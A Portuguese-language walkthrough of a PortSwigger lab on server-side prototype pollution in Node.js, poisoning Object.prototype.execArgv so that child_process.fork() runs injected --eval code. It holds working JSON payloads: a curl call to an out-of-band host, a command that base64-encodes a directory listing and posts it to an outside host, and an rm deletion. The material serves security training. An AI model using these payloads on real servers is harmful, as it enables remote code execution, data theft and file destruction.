# Lab 09 — Remote Code Execution via Server-Side Prototype Pollution

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/prototype-pollution/server-side/lab-server-side-prototype-pollution-remote-code-execution  
**Categoria:** Prototype Pollution

## Objetivo
Executar comandos arbitrários no servidor via prototype pollution em ambiente Node.js, explorando o gadget `execArgv` do módulo `child_process`, e deletar o arquivo `/home/carlos/morale.txt`.

## Vulnerabilidade
A aplicação Node.js usa `child_process.fork()` para executar maintenance jobs no painel administrativo. O método `fork()` usa `process.execArgv` para configurar os argumentos do processo Node filho. Ao poluir `Object.prototype.execArgv`, todos os objetos sem essa propriedade a herdam do protótipo — fazendo com que o fork injete argumentos arbitrários no Node filho, incluindo `--eval` que executa código JavaScript arbitrário, equivalente a RCE.

## Passos para resolver
1. Faça login, capture `POST /my-account/change-address` e confirme a vulnerabilidade:
   ```json
   {
     "address_line_1": "Wiener HQ",
     "__proto__": {
       "json spaces": 10
     }
   }
   ```
   Indentação aumentada confirma prototype pollution server-side.
2. Navegue até o painel admin e observe a funcionalidade de "maintenance jobs".
3. Envie o payload de RCE via `execArgv`.
4. No painel admin, acione os "maintenance jobs".
5. Verifique no Burp Collaborator se houve interação DNS/HTTP (confirma RCE).
6. Envie o payload de deleção e acione os jobs novamente.

## Payload / Script

**Reconhecimento — confirmar RCE:**
```json
{
  "address_line_1": "Wiener HQ",
  "__proto__": {
    "execArgv": [
      "--eval=require('child_process').execSync('curl https://SEU-COLLABORATOR-ID.oastify.com')"
    ]
  }
}
```

**Exfiltração de dados:**
```json
{
  "__proto__": {
    "execArgv": [
      "--eval=require('child_process').execSync('ls /home/carlos | base64 | curl -d @- https://SEU-COLLABORATOR-ID.oastify.com')"
    ]
  }
}
```

**Payload de deleção (objetivo do lab):**
```json
{
  "__proto__": {
    "execArgv": [
      "--eval=require('child_process').execSync('rm /home/carlos/morale.txt')"
    ]
  }
}
```

## Por que funciona
`child_process.fork()` no Node.js aceita um objeto de opções com a propriedade `execArgv` para passar argumentos ao executável Node do processo filho. Internamente, se `execArgv` não está definido nas opções, o Node herda os `process.execArgv` globais. Ao poluir `Object.prototype.execArgv`, qualquer objeto de opções passado ao `fork()` que não tenha `execArgv` explícito herda o array malicioso do protótipo. O argumento `--eval` faz o Node filho executar o código JavaScript fornecido como string imediatamente na inicialização, com os mesmos privilégios do processo pai — resultando em execução remota de código com acesso completo ao sistema de arquivos e rede do servidor.
